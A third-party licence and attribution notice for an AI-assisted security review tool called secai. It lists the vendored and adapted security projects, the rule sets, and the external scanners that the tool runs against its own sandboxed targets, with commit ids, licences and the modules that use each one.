# Third-party notices

secai includes material from the open-source projects below. Each keeps its own licence; the full licence text of every
one is in its folder under [`third_party/`](third_party/). Files in `third_party/` are **unmodified copies** of the
upstream files at the commit named here. Code in `secai/` that reads or derives from them is secai's own and says so in
its module docstring.

| Project | Licence | Copyright | Upstream commit | Vendored (unmodified) | Used by |
|---|---|---|---|---|---|
| [gitleaks/gitleaks](https://github.com/gitleaks/gitleaks) | MIT | (c) 2019 Zachary Rice | `5f6ec56` | `third_party/gitleaks/gitleaks.toml` (222 secret-detection rules + allowlists) | [`secai/secrets.py`](secai/secrets.py): module 4 secret scan. The interpreter is ours; the rules are theirs. |
| [OWASP/pytm](https://github.com/OWASP/pytm) | MIT | (c) 2018 Main Project Contributors | `381dea0` | `third_party/pytm/threats.json` (113 threats, CAPEC-derived) | [`secai/threatlib.py`](secai/threatlib.py): module 3 catalog block and gap report. pytm's `condition` expressions are not executed. |
| [cloudflare/security-audit-skill](https://github.com/cloudflare/security-audit-skill) | MIT | (c) 2025-2026 Cloudflare, Inc. | `c1c8a8c` | `third_party/security-audit-skill/` (ATTACK-CLASSES, WEB-PROTOCOL-AND-AUTH, AI-AND-LLM, CLIENT-SIDE, DATA-ISOLATION-AND-LIFECYCLE, CLOUD-AND-DEPLOYMENT) | [`secai/guides.py`](secai/guides.py) / [`secai/hunters.py`](secai/hunters.py): module 4 specialist hunters (`review --hunt`) and module 2 domain rules (`design --guides`). The verifier ([`secai/verify.py`](secai/verify.py)) and the three-verdict scheme follow the skill's design but the prompts are secai's own. [`secai/trace_check.py`](secai/trace_check.py) is **ported from** the semantic checks of `validate-findings.cjs` (`isSafeRelativeSourcePath`, the entrypoint -> propagation -> sink trace rule); the check against the real files is added. [`secai/ledger.py`](secai/ledger.py) is **ported from** the coverage-ledger design in `RECONNAISSANCE.md` and the rules of `validate-coverage-ledger.cjs` (non-lossy percent-encoded `coverage_id`, the status table, path safety, carry-over for repeat runs), scaled down from their multi-agent protocol to one process; the content fingerprint and incremental skip are added. |
| [qodo-ai/pr-agent](https://github.com/qodo-ai/pr-agent) | MIT | (c) 2026 The PR Agent | `0624ad2` | `third_party/pr-agent/LICENSE` only (code is adapted, not copied as a file) | [`secai/pr_state.py`](secai/pr_state.py): **derived from** `pr_agent/algo/review_finding_state.py` and `inline_comment_dedup.py` - fingerprint, hidden versioned state marker with `-->` escaping, ACTIVE/RESOLVED + reopen counter, resolved cap, conservative resolution. Rewritten for secai's `PRComment`; findings are identified by file + CWE + quoted code rather than by wording. |
| [reviewdog/reviewdog](https://github.com/reviewdog/reviewdog) | MIT | (c) 2016 haya14busa | `237e1c7` | `third_party/reviewdog/LICENSE` only | [`secai/pr_review.py`](secai/pr_review.py) `unquote_c_style`: port to Python of `unquoteCStyle` in `diff/parse.go` (itself a port of git's `quote.c`). |
| [matiasb/python-unidiff](https://github.com/matiasb/python-unidiff) `unidiff` | MIT | (c) 2012 Matias Bordese | n/a (installed as a dependency, not copied) | none | `secai/pr_review.py` `parse_added_lines` reads the diff with it. |
| [KyleSau/reviewbench](https://github.com/KyleSau/reviewbench) | MIT | (c) 2026 Kyle Saunders | `71104b4` | `third_party/reviewbench/LICENSE` only | [`eval/pr_scoring.py`](eval/pr_scoring.py): **ported from** `matching.py`, `metrics.py` and `gate.py` - the deterministic matcher (same file, line window, compatible weakness), one-to-one greedy assignment by distance with duplicates counted against the reviewer, errored / refused runs never scored as "found nothing", `None` for a zero denominator, Wilson intervals, clean-PR false-alarm rate, and the regression gate that refuses to compare different datasets. Adapted to CWE equivalence tables; the changed-line, evidence, known-finding and verdict metrics are secai's own. |
| [ossf-cve-benchmark/ossf-cve-benchmark](https://github.com/ossf-cve-benchmark/ossf-cve-benchmark) | MIT | OpenSSF CVE Benchmark authors | `91c59fd` | none (nothing is copied or vendored) | [`eval/ossf_cases.py`](eval/ossf_cases.py), `eval/ground_truth_ossf.yaml`: **adopted (AI review)** as a second PR-review evaluation set. The benchmark is metadata only (per CVE: project git URL, vulnerable `prePatch` commit with the weakness file and line, fixed `postPatch` commit, CWEs). It is cloned at run time into untracked `targets/ossf-cve-benchmark`; the 200+ projects' commits are fetched at run time into untracked `targets/ossf_repos` and are never committed here. Only the facts derived from them (case ids, commit SHAs, changed-file lists, expected lines computed from the real diff) are committed. The PR construction (a vulnerable PR and its own fix PR per CVE), the scoring and the sampler are secai's own. |
| [gemini-cli-extensions/security](https://github.com/gemini-cli-extensions/security) | Apache-2.0 | Copyright 2025 Google LLC (source-file headers) | `2227f3c` | `third_party/gemini-cli-extensions-security/LICENSE` only | [`secai/verify.py`](secai/verify.py) `FinalFilter`: the five-question final review filter of `GEMINI.md` (executable non-test code, exact lines, direct evidence, fixable in this code, plausible impact), **rewritten** as five booleans decided by code; and [`secai/allowlist.py`](secai/allowlist.py): the idea of `vuln_allowlist.txt` (a disagreement becomes a recorded suppression with a justification), in secai's own YAML format. **Changed:** the filter is structured output checked by code, not a prose checklist. |
| [GitHubSecurityLab/seclab-taskflows](https://github.com/GitHubSecurityLab/seclab-taskflows) | MIT | Copyright GitHub, Inc. | `29c49a9` | `third_party/seclab-taskflows/LICENSE` only | [`secai/verify.py`](secai/verify.py) `INTENDED_USE`: the rules of `prompts/audit/audit_issue.yaml` that intended functionality is not a vulnerability (admin UI, CLI for trusted users, dashboards), that credentials stolen outside the code are out of scope, and that a vulnerability needs an attack scenario with file, line, input and privilege gained; **paraphrased** in secai's wording. |
| [ellipse2v/SecOpsTM](https://github.com/ellipse2v/SecOpsTM) | Apache-2.0 | Copyright 2025 ellipse2v (source-file header) | `9313b63` | `third_party/SecOpsTM/LICENSE` only | [`secai/threat_grounding.py`](secai/threat_grounding.py) (flag a CVE the input never supplied, a technology the design never mentions) and `run_stability` in [`eval/evaluate_design.py`](eval/evaluate_design.py) (run-to-run Dice and recurrence): the ideas of `ai_threat_grounding.score_grounding` and `docs/evaluation.md`, **re-implemented**, no code copied. |
| [xbow-engineering/validation-benchmarks](https://github.com/xbow-engineering/validation-benchmarks) | Apache-2.0 | Copyright 2024- XBOW USA Inc. (its NOTICE) | `a16cb1b` | **not vendored**: fetched on demand into the git-ignored `targets/xbow` by `scripts/fetch_targets.sh xbow` (the challenges are intentionally vulnerable) | [`eval/xbow_kit.py`](eval/xbow_kit.py): lists the single-service challenges, prepares a copy without the hint files and with a random flag kept outside it, and scores flag capture; no benchmark code or data is copied into the repository. |
| [securego/gosec](https://github.com/securego/gosec) | Apache-2.0 | Copyright 2016 Hewlett Packard Enterprise Development LP and contributors (its source headers) | `14c7134` | **not vendored**: read from a checkout the person fetches | The list of Go constructs it audits (rules G101-G507) guided the `go-*` rules of [`secai/polyglot.py`](secai/polyglot.py), which are written here as line patterns (gosec itself is AST/SSA code and is not copied); its per-rule code samples, with the number of issues it expects, are read by [`eval/gosec_samples.py`](eval/gosec_samples.py) as an out-of-sample test of those patterns (the samples are not copied into the repository). |
| [GreyDGL/PentestGPT](https://github.com/GreyDGL/PentestGPT) | MIT | (c) 2023 Grey_D | `e8b1bb7` | `third_party/PentestGPT/LICENSE` only | `ScanFinding.evidence_quote` / `keep_traceable` in [`secai/dynamic_scan.py`](secai/dynamic_scan.py): evidence must be an exact quote of what the runtime recorded (idea of `execution.py _exact_receipt_slice`), re-implemented. |
| [vxcontrol/pentagi](https://github.com/vxcontrol/pentagi) | MIT | (c) 2025 PentAGI Development Team (its `EULA.md` was not read) | `cffed94` | `third_party/pentagi/LICENSE` only | [`secai/agent.py`](secai/agent.py) `MAX_REPEATS` / `MAX_STATEFUL_REPEATS`: the idea of `repeatingDetector` (the same call repeated is answered with the earlier result, then aborted), re-implemented. |
| [anthropics/claude-code-security-review](https://github.com/anthropics/claude-code-security-review) | MIT | (c) 2025 Anthropic | `0c6a49f` | `third_party/claude-code-security-review/LICENSE` only | [`secai/exclusions.py`](secai/exclusions.py): the "hard exclusions" and "precedents" of `findings_filter.py` and `.claude/commands/security-review.md`, **rewritten** for secai's finding model (derived work); and [`secai/llm.py`](secai/llm.py) `PRECEDENTS`: eight items of the PRECEDENTS and HARD EXCLUSIONS lists in `claudecode/claude_api_client.py` (UUIDs, environment variables, React XSS, client-side permission checks, `../` over HTTP, hardening, crashes, MEDIUM only if concrete), copied in substance and given to the verifier only; the items that contradict a secai requirement (rate limiting, secrets on disk, audit logs) were left out. |
| [OWASP/ASVS](https://github.com/OWASP/ASVS) 5.0.0 | **CC BY-SA 4.0** | (c) OWASP Foundation | `2b47a9d` | `third_party/asvs/` (flat JSON, CWE mapping, be->5.0.0 mapping, licence) | [`policies/asvs_5.0.yaml`](policies/asvs_5.0.yaml) (generated by [`scripts/import_asvs.py`](scripts/import_asvs.py)) reproduces the requirement text verbatim, so **that file is CC BY-SA 4.0** (ShareAlike applies to it, not to the rest of secai). Changes are listed in its header. |
| [OWASP/threat-dragon](https://github.com/OWASP/threat-dragon) | Apache-2.0 | (c) OWASP Threat Dragon contributors | `main` (fetched 2026-10) | `third_party/threat-dragon/threat-dragon-v2.schema.json` (unmodified) | [`secai/threat_dragon.py`](secai/threat_dragon.py): module 3 export as a Threat Dragon v2 model; the test validates the output against this schema. |
| MITRE [CWE](https://cwe.mitre.org) / [CAPEC](https://capec.mitre.org) | MITRE terms of use (royalty-free; MITRE's copyright and licence must be reproduced in any copy) | (c) The MITRE Corporation | CWE 5.0 XML, CAPEC 3.9 XML, downloaded 2026-10-31 | `third_party/mitre/ids.json`: **derived table** (984 CWE and 615 CAPEC ids with names and status; no descriptions), made by [`scripts/import_mitre_ids.py`](scripts/import_mitre_ids.py); `third_party/mitre/NOTICE.txt` reproduces the notice | [`secai/threat_checks.py`](secai/threat_checks.py): module 3 checks that the ids in a threat's `references` exist. |
| [mitre-atlas/atlas-data](https://github.com/mitre-atlas/atlas-data) | Apache-2.0 | (c) 2021-2026 MITRE | `dist/ATLAS.yaml` v5.6.0, fetched 2026-10-31 | `third_party/mitre/ids.json` (170 technique ids and names, **derived**) + `third_party/mitre/ATLAS-LICENSE.txt` (MITRE's header and the Apache-2.0 text) | same: AI/LLM technique ids (AML.T####) in module 3 references. |
| [usestrix/strix](https://github.com/usestrix/strix) | Apache-2.0 | (c) Strix contributors | `fde37a1` | `third_party/strix/skills/{vulnerabilities,analysis,frameworks,protocols,technologies,cloud,custom,coordination,reconnaissance,scan_modes,tooling}/` - every skill group Strix ships, 75 files, unmodified (see `third_party/strix/NOTICE`) + `LICENSE` | [`secai/skill_lib.py`](secai/skill_lib.py): module 5b `scan --skills`. Reads the files as reference text: *Testing Methodology* / *Key Vulnerabilities* go to the planner, *Validation* / *False Positives* to the judge, mapped per weakness class in `policies/scan_categories.yaml`; the rest are reachable through `get_skill` for catalogue completeness, though `coordination` (multi-agent orchestration), `reconnaissance` (live internet recon) and `tooling` (CLI syntax for a model driving nmap/ffuf/sqlmap itself) describe capabilities secai's architecture does not have (one agent, an internet-less sandbox, code-built external-scanner flags) - see the comment above `LIBRARY_GROUPS` in `skill_lib.py`. secai's own prompts, probe schema and sandbox limits are unchanged and still decide what can be sent. (The counter-evidence and severity-calibration discipline in `JUDGE_SYSTEM` was earlier rewritten in secai's own words from `analysis/`; 2026-11-10, `scan_modes/diff.md`'s diff-review scope rules were wired directly into `secai/pr_review.py`'s `SYSTEM`, also rewritten, not copied - see the entry below.) |
| [visa/visa-vulnerability-agentic-harness](https://github.com/visa/visa-vulnerability-agentic-harness) | Apache-2.0 (its `NOTICE` and every file header say so; its `LICENSE` file holds only the licence boilerplate with "Copyright 2026 VISA, Inc.", and GitHub reports NOASSERTION) | Copyright 2026 Visa, Inc. | `0e6f00d` | `third_party/visa-vulnerability-agentic-harness/` (`LICENSE`, `NOTICE`, and two skills copied unmodified: `missing-controls.md`, `sibling-instances.md`, from `vvaharness/skills/*/SKILL.md`) | [`secai/review_lenses.py`](secai/review_lenses.py): served to the `review --agent` model by the `get_lens` tool |
| [openai/codex-security](https://github.com/openai/codex-security) | Apache-2.0 | Copyright 2025 OpenAI | `main` (fetched 2026-11-11) | not vendored - one documented GitHub convention, read and applied | [`secai/report.py`](secai/report.py) `_SARIF_SECURITY_SEVERITY`/`code_sarif`: GitHub code scanning's `security-severity` rule property (a 0-10 score its UI ranks/filters alerts by, separate from SARIF `level`, which alone collapsed critical/high into one bucket and low/info into another in secai's existing export). The exact scores (9.5/8.0/5.0/2.0, `info` omits the property) are GitHub's own documented convention, read here from `plugins/codex-security/references/sarif-adapter.md`, which states them cleanly; nothing else from this repo is used. |
| [dolevf/graphql-cop](https://github.com/dolevf/graphql-cop) | MIT | (c) 2022 Dolev Farhi | `1.16` | two checks re-implemented (see below) **and** the real tool itself, installed and run as-is: `docker/scanner.Dockerfile` clones tag `1.16` to `/opt/graphql-cop`, unmodified | [`secai/oracles.py`](secai/oracles.py) `graphql_introspection` and `graphql_mutation_over_get`: the idea of `lib/tests/info_introspect.py` (query `__schema { types { name fields { name } } }`) and `lib/tests/info_get_based_mutation.py` (a mutation sent as a GET request is CSRF-class), re-implemented with a control added (graphql-cop's own checks have none: a single query, checked for a keyword in the response). **Separately**, the real `graphql-cop` CLI is installed and run as one more entry in the `run_scanner`/`run_external_scanners` suite ([`secai/external_scanners.py`](secai/external_scanners.py) `parse_graphql_cop`, alongside nuclei/nikto/sqlmap/wapiti) for the DoS-shaped checks (alias/batch/directive overloading) that don't fit the oracle payload+control shape - no code copied for that part, the tool runs unmodified inside the isolated scanner container. |
| [SnailSploit/Claude-Red](https://github.com/SnailSploit/Claude-Red) | MIT | (c) 2024-2025 SnailSploit / Kai Aizen | `fd81441` | `third_party/claude-red/LICENSE` only; the 79 `SKILL.md` files themselves are copied unmodified into `policies/claude_red_skills/` (secai's own data tree, not `third_party/`) | [`secai/skill_lib.py`](secai/skill_lib.py) `_claude_red_entries`/`catalogue`/`skill_text`: reachable through the agent's `get_skill` tool, for catalogue completeness (same reasoning as four of Strix's own groups, above); not wired into `policies/scan_categories.yaml`'s planning/judging mechanism. Separately, two ideas from it (`waf-bypass`, `parameter-pollution`) were rewritten, not just copied, as `policies/secai_skills/vulnerabilities/*.md` - see the entries below for both. |
| [anthropics/defending-code-reference-harness](https://github.com/anthropics/defending-code-reference-harness) | Apache-2.0 | (c) 2026 Anthropic | `d3bea6b` | `third_party/defending-code-reference-harness/LICENSE` only | [`secai/pr_review.py`](secai/pr_review.py) `vote_merge()`'s `near_miss_policy` parameter: the idea of `.claude/skills/triage/SKILL.md` "3c. Tally votes" - a split/no-majority vote across independent verifier passes is an explicit, named policy choice (precision: drop it; recall: keep it, flagged), not silently dropped - re-implemented for secai's own vote shape (groups of matched comments, not a pre-identified candidate's TRUE/FALSE/CANNOT_VERIFY tally); no text or code copied, see docs/related_work.md §22. |
| [Lazarus-AI/clearwing](https://github.com/Lazarus-AI/clearwing) | MIT | (c) 2026 Eric Hartford | `975c23d` | `third_party/clearwing/LICENSE` only | [`secai/variant_search.py`](secai/variant_search.py): the idea of `clearwing/sourcehunt/variant_loop.py`'s "Variant Hunter Loop" - turn one confirmed finding into a cheap regex + description via the model, then grep the rest of the repo for structural matches, excluding the finding's own file:line, as new unverified candidates. Re-implemented for secai's own `Finding` model and file-walking convention (`code_scan.iter_source_files`, not clearwing's own `os.walk` loop); no code copied. Not yet wired into any CLI command - see docs/related_work.md §22. |

## External tools invoked (installed, not vendored)

The optional external DAST suite ([`secai/external_scanners.py`](secai/external_scanners.py), module 5b) does
**not** copy or link any of these projects' code into secai. They are installed as separate programs in a
dedicated Docker image ([`docker/scanner.Dockerfile`](docker/scanner.Dockerfile)) and **invoked as independent
processes** against secai's own sandboxed target; secai only reads their textual/JSON output. This is mere
aggregation / use, not derivation, so no source is redistributed here - but the tools are listed for
transparency. Each is pinned in the Dockerfile; bump deliberately. A user who builds the scanner image obtains
these under their own licences from upstream.

| Tool | Licence | Invoked as | Output parsed by |
|---|---|---|---|
| [projectdiscovery/nuclei](https://github.com/projectdiscovery/nuclei) | MIT | `nuclei -u <target> -jsonl` (templates baked offline at build) | `parse_nuclei` |
| [sullo/nikto](https://github.com/sullo/nikto) | **GPL-2.0** | `nikto -h <target> -Format json` | `parse_nikto` |
| [sqlmapproject/sqlmap](https://github.com/sqlmapproject/sqlmap) | **GPL-2.0+** | `sqlmap -u <target> --batch ...` | `parse_sqlmap` |
| [wapiti-scanner/wapiti](https://github.com/wapiti-scanner/wapiti) | **GPL-2.0** | `wapiti -u <target> -f json` | `parse_wapiti` |

The target they scan is always the application secai itself builds and runs in a disposable container on an
`--internal` network (no internet, no host access), never an external URL - the same scope as the rest of
module 5.

## Examined, nothing copied

Read for ideas only (licence confirmed from the cloned `LICENSE` file); no code, prompt or data was taken from these:

- The rest of qodo-ai/pr-agent (beyond the two files above): its large-PR / diff-compression code was not read; the
  batch-by-file PR review in [`secai/pr_review.py`](secai/pr_review.py) is secai's own design.
- `claudecode/evals/` of [anthropics/claude-code-security-review](https://github.com/anthropics/claude-code-security-review) (MIT, `0c6a49f`; the
  repository's *other* files are used, see above). Read in full: it is a **runner** for auditing real GitHub PRs (clone, git
  worktrees, locks, timeouts) that records success, runtime and the number of findings. It has **no ground truth and no
  precision/recall**, so it is not a scoring harness and nothing was taken from it. (An earlier plan in this repository's
  notes described it as a scoring design; that was wrong.) secai's scoring stays in `eval/` against OWASP Benchmark
  and `vuln_shop`.
- [Threagile/threagile](https://github.com/Threagile/threagile) - MIT (`74e323e`). No file or code copied. Five of its risk-rule ids (unencrypted-communication, unguarded-direct-datastore-access, dos-risky-access-across-trust-boundary, missing-authentication, unencrypted-asset) and their CWE numbers are cited in [`secai/threat_checks.py`](secai/threat_checks.py); the rules there are re-implemented by the secai authors over secai's own schema.
- Hernan, Lambert, Ostwald, Shostack, *Uncover Security Design Flaws Using The STRIDE Approach*, MSDN Magazine, 2006 (Figure 5, which STRIDE categories apply to which element type): a four-row fact table, cited in `secai/threat_checks.py`; no text copied.
- [awslabs/threat-designer](https://github.com/awslabs/threat-designer) - Apache-2.0 (`2bec24e`). Used as text only, see the `third_party/threat-designer/prompts.py` row below (`secai/threat_knowledge.py` reads its quality-guidance block); no code copied.
- [RedHatProductSecurity/agentic-threat-modeling](https://github.com/RedHatProductSecurity/agentic-threat-modeling) - Apache-2.0. **Adopted AI review (idea only, no file or text copied):** profile the likely threat actors (its list of eight: apt, crime, insider, negligent, hacktivist, opportunistic, competitor, supply-chain) before listing threats. Implemented from scratch in `secai/threat_actors.py` as the opt-in `secai threats --actors`. Measured 2026-11-24 on d1-d4 x3: no significant gain (see docs/changelog.md); the list is an AI-assisted project's, not validated by the thesis author.
- [mrwadams/stride-gpt](https://github.com/mrwadams/stride-gpt) (MIT) and TM-Bench (tmbench.com, no public repository or data found): read for ideas only, nothing used.

### Rule sources checked for the SAST layer (licence read from each cloned `LICENSE`), none vendored

| Source | Licence | Decision |
|---|---|---|
| semgrep/semgrep-rules (`16b9e6d`) | Semgrep Rules License v1.0 (not an open-source licence) | not copied |
| trailofbits/semgrep-rules (`31390b3`) | AGPL-3.0 | not copied (strong copyleft) |
| opengrep/opengrep-rules (`f1d2b56`) | Commons Clause condition on top of the licence | not copied |
| duo-labs/dlint (`b6029c4`) | BSD 3-clause | permissive, but 37 Python checks that overlap Bandit (already run), none mapped to a CWE; not integrated |
| PyCQA/bandit (`68ebe11`) | Apache-2.0 | used as an external tool, as before |

So the Flask taint rules in [`rules-candidates/python-taint.yaml`](rules-candidates/python-taint.yaml) and the cookie rule in
[`rules/python-security.yaml`](rules/python-security.yaml) are **written by the secai authors**, from public knowledge of
Flask's request API and of each sink - no rule text was copied from any of the sources above.

Earlier rounds of reading (stride-gpt, iris, vulnhuntr, ...) are recorded in
[`docs/related_work.md`](docs/related_work.md) and [`docs/open_source_map.md`](docs/open_source_map.md). AGPL/GPL projects
(vulnhuntr, Kodus, OWASP Benchmark for Python and for Java, the latter fetched only to measure the Java rules) are never copied or vendored.

## secai's own licence

**2026-11-29: secai's own code is now AGPL-3.0-or-later** (see [LICENSE](LICENSE), Copyright (C) 2026 DuyPhuc-hust).
Before this date the repository had no licence file at all (default all-rights-reserved). The owner chose AGPL-3.0
deliberately, after being told plainly what it means (network-use copyleft: anyone who uses secai as a hosted
service must be given the complete corresponding source; no plan to commercialise it as closed-source, so this
costs nothing in practice) - specifically so that logic from AGPL-3.0 sources already researched here (ARTEX,
BaaRai/ARTEX - see the ARTEX entries elsewhere in this file and docs/related_work.md §24-26) can be ported
directly into secai's own Python code going forward, not merely credited as an idea. Everything adopted from
ARTEX BEFORE this date was idea-only, rewritten from scratch (see those entries); anything ported afterward may
carry real logic across, and is noted as such at the point it happens. The MIT/Apache/BSD notices above only
require that the licence texts in `third_party/` travel with the copied files, which they do - those vendored
files keep their own original licences regardless of secai's own.

### Module 3 research round (2026-10-31): sources read, licence from each cloned file, nothing else vendored

| Source | Licence | Decision |
|---|---|---|
| awslabs/threat-composer (`6c13dfa`) | Apache-2.0 (header of the LICENSE file) | schema and `eval/` design are candidates; not vendored: Threat Dragon is already the export target. Idea kept: expected-quality thresholds per fixture. |
| RedHatProductSecurity/agentic-threat-modeling (`2a4cf72`) | Apache-2.0 | idea only (per-STRIDE question lists, data-classification table, citation rule); mostly prose, nothing copied |
| philocyber/argus-tm (`ca3aef5`), emmanuelgjr/llm-threat-modeling-agents (`3a3c0df`), castlebbs/llm-threat-modeling (`b43901c`) | Apache-2.0 + NOTICE, MIT, MIT | ideas only (evidence-backed findings, MAESTRO-layer tagging, abuse-case to asset step); 2-3 stars each, quality unverified |
| OWASP/threat-model-cookbook (`83f391f`) | CC BY 4.0 | example models as PlantUML; possible test designs later, with attribution; not vendored |
| threatspec/threatspec (`0c03d60`) | MIT | idea only (threats as code annotations); dead since 2020 |
| OWASP Top 10 for LLM Applications repo | **CC BY-SA 4.0** | not copied (ShareAlike); ids cited only |
| OWASP AI Security and Privacy Guide repo | no LICENSE file found | not copied; cite only |
| CloudSecurityAlliance/MAESTRO repo | README says MIT, no LICENSE file; the repo is a web app, not the framework text | skipped |
| mitre/cti (ATT&CK, CAPEC STIX) | MITRE licence text (reproduce copyright + licence) | not needed: CAPEC ids come from the CAPEC XML above |
| ACSE-Eval dataset (Hugging Face) | dataset licence not stated in the paper; code MIT | not downloaded; metrics (framework coverage, ROUGE-L, embedding similarity) cited in docs/related_work.md |

### Sixth research round (2026-11-04): sources read, licence from each cloned LICENSE file, nothing vendored

No file, prompt, schema or data was copied from these; each mechanism was rewritten in secai's own words. Idea sources are named in the docstring that uses them.

- cisco-open/ai-deep-sast (Apache-2.0, `741a9e0`), google/mantis (Apache-2.0, `1e15346`), vercel-labs/deepsec (Apache-2.0, `4fa6722`), gadievron/raptor (MIT, `8f8c992`): module 4 (`secai/call_context.py`, `sinks.CLASS_NOTES`, `agents.HEDGE`).
- 0xSteph/pentest-ai (MIT, `97bc34c`), JoasASantos/NeuroSploit (MIT, `92e8959`): module 5 replay (`dynamic_scan.replay_check`).
- mrwadams/stride-gpt (MIT, `17f6ebf`): module 3 agentic check (`threat_checks.asi_check`).
- Read for ideas only because of the licence: trailofbits/skills (CC BY-SA 4.0), OWASP LLM Top 10 repository (CC BY-SA 4.0), Keygraph/Shannon (AGPL-3.0), straylabs-ai/deadend-cli (AGPL-3.0), trailofbits/buttercup (AGPL-3.0), Team-Atlanta/aixcc-afc-atlantis (LICENSE file GPL-3.0), Yrek/TMSupportAgent (Business Source License 1.1).
- usnistgov/oscal-content (public domain, CC0, `f0de6d8`): **vendored unmodified** in `third_party/nist-800-53/` (the SP 800-53 Rev 5.2.0 LOW, MODERATE and HIGH baseline resolved-profile catalogs, minified OSCAL JSON, with that project's LICENSE.md and a NOTICE); `scripts/import_nist80053.py` derives `policies/nist_800_53_moderate.yaml` from it.
- Ideas rewritten with no text copied, added after the first list: raptor `trust_level` (`secai/trust.py`), stride-gpt `drawio_parser` (`secai/drawio.py`), llm-threat-modeling-agents `utils/diff.py` (`secai/threat_diff.py`), pentest-ai and NeuroSploit oracles (`secai/oracles.py`), Trail of Bits variant-analysis (idea only, CC BY-SA) and raptor `hunt.md` (`sinks.variant_leads`), ai-deep-sast coverage guide (`agents.HIGH_PRIORITY`).

### Copied unmodified in the seventh round (2026-11-04), licence file and NOTICE beside each

| Directory | Source | Licence | Used by |
|---|---|---|---|
| `third_party/project-codeguard/` (23 markdown rules) | Project CodeGuard, (c) 2025 Cisco Systems, Inc., as shipped in cisco-open/ai-deep-sast `config/codeguard/` | CC BY 4.0 (attribution only, no ShareAlike; credit and link kept in the NOTICE and in every tool result) | `secai/guidance.py` `get_guidance` (module 4 agent) |
| `third_party/threat-modeling-agent-skills/` (`stride.md`, `dread.md`, `pasta.md`) | ivan-sincek/threat-modeling-agent-skills, (c) 2026 Ivan Sincek | MIT | `secai/guidance.py` `get_method` (module 3 agent) |
| `third_party/deepsec/slug-notes.ts` | vercel-labs/deepsec | Apache-2.0 | `secai/guidance.py` `deepsec_note` (three notes shown with the authz-endpoint notes) |
| `third_party/raptor/hunt.md` | gadievron/raptor | MIT | `secai/review_lenses.py` lens `variant-hunt` |

Considered and not copied: raptor `stage-f-review.md` (bound to raptor's own output files), mantis `SKILL.md` files (bound to its sub-agent and state plumbing), stride-gpt `agentic.md` (MIT file, but it paraphrases OWASP text whose licence is CC BY-SA).

### Copied unmodified in the eighth round (2026-11-05, modules 1 to 3), licence file and NOTICE beside each

| Directory | Source | Licence | Used by |
|---|---|---|---|
| `third_party/threat-composer/` (`threatStatementExamples.json`, `GenAIChatbot.threatpack.json`) | awslabs/threat-composer | Apache-2.0 | `secai/threat_knowledge.py`: example threat statements per STRIDE letter; reference GenAI chatbot threats for a design that uses a language model |
| `third_party/threat-designer/prompts.py` | awslabs/threat-designer | Apache-2.0 | `secai/threat_knowledge.py` reads its `<quality_guidance>` block and the THREAT SOURCES / TRUST BOUNDARIES / DATA FLOWS paragraphs of `<methodology>` as text (the module is not imported) |
| `third_party/mcsb/Microsoft_cloud_security_benchmark_v1.xlsx` | Microsoft cloud security benchmark v1, MicrosoftDocs/SecurityBenchmarks | CC BY 4.0 (attribution only; credit, link and "changes were made" are in the NOTICE and the generated file's header) | `scripts/import_mcsb.py` -> `policies/mcsb_v1.yaml` (86 controls); `secai/design_knowledge.py` |
| `third_party/ossf-security-baseline/` (`OSPS-*.yaml`, `mappings/`) | ossf/security-baseline | Apache-2.0 | `scripts/import_ossf_osps.py` -> `policies/ossf_osps_baseline.yaml` (67 requirements, maturity levels, cross-walks) |
| `third_party/nist-ssdf/NIST_SP800-218_ver1_catalog.json` | usnistgov/oscal-content, NIST SP 800-218 SSDF | public domain, CC0 waiver | `scripts/import_ssdf.py` -> `policies/nist_ssdf.yaml` (42 tasks) |

Considered and not copied: Threagile (MIT; its 43 risk rules are Go code, and its checks need model fields secai's schema lacks, so they stay a reference), center-for-threat-informed-defense/mappings-explorer
(Apache-2.0, NIST 800-53 to ATT&CK, 2 MB; a threat cites CAPEC and CWE ids here, not ATT&CK techniques, so nothing consumes it yet), OpenThreatModel (CC BY-SA), CSA MAESTRO (no LICENSE file), OpenCRE data (the data
licence was not verified), OWASP AI Exchange (repository and licence not verified), NIST SP 800-53 SA-8 enhancements (abstract; would add "insufficient evidence"), the CNCF security whitepaper and
obsTR threat-modeling-templates (single-author, not authoritative; not copied yet).

### Written for secai, not copied (2026-11-05)

`rules/javascript-security.yaml` (13 Semgrep rules for JavaScript and TypeScript) was written by the secai authors from public knowledge of the Node and Express APIs. No rule text was taken from the Semgrep registry
(Semgrep Rules License, not redistributable), from opengrep-rules (Commons Clause), from Trail of Bits (AGPL-3.0) or from any other rule set. Developed while reading OWASP NodeGoat (Apache-2.0, fetched by
`scripts/fetch_targets.sh nodegoat`, never copied into this repository); `eval/ground_truth_nodegoat.yaml` records only file names, CWE ids and line numbers.


### Web UI design guidance and fonts (2026-11-05)

| Path | Source | Licence | Use |
|---|---|---|---|
| `third_party/ui-design-skills/frontend-design/` | anthropics/skills, frontend-design | Apache-2.0 | reading material for the UI redesign; not shipped |
| `third_party/ui-design-skills/jakubkrehel-skills/` | jakubkrehel/skills | MIT | same |
| `third_party/ui-design-skills/ui-ux-pro-max/` (two CSV files) | nextlevelbuilder/ui-ux-pro-max-skill | MIT | same; its scripts were not run |
| `secai/static/fonts/` (IBM Plex Sans 400/500/600, IBM Plex Mono 400, latin subset) | IBM Plex, via Fontsource | SIL OFL 1.1 (licence files beside the fonts) | served same-origin by the web app |

### Agent Threat Rules (2026-11-05)

| Path | Source | Licence | Use |
|---|---|---|---|
| `third_party/atr/rules/` (89 YAML files: `tool-poisoning` and `skill-compromise`, pattern tier, with test cases) | Agent-Threat-Rule/agent-threat-rules, commit 8dcd3a6d | MIT (`third_party/atr/LICENSE`) | `secai/agent_files.py`, `review --agent-files on`: static scan of MCP configs, SKILL.md and agent instruction files. Copied unmodified; 79 are used (7 are not reproduced by secai's engine on their own examples, 3 are noisy on documentation). |

Read and not copied: Aguara (garagon/aguara, Apache-2.0 per its listings; 177 rules in a Go scanner; licence file not opened), Agentic Radar (splx-ai/agentic-radar, Apache-2.0 per its listings; maps LangGraph/CrewAI/AutoGen
workflows to OWASP risks; licence file not opened), CVE-Bench (uiuc-kang-lab/cve-bench, Apache-2.0 per its listings; 40 Docker-hosted CVEs for exploit agents; a candidate benchmark for module 5, not fetched, it
needs a model).
- cncf/tag-security (documentation CC BY 4.0; the repository LICENSE.md also holds an Apache-2.0 text, so GitHub reports no single licence, 5fb87f4): **49 project self-assessments vendored unmodified** in `third_party/cncf-tag-security/` with LICENSE.md and a NOTICE (attribution to the CNCF TAG Security community and each file's named authors). Used as real design documents to test `secai/design_completeness.py`; no labels.
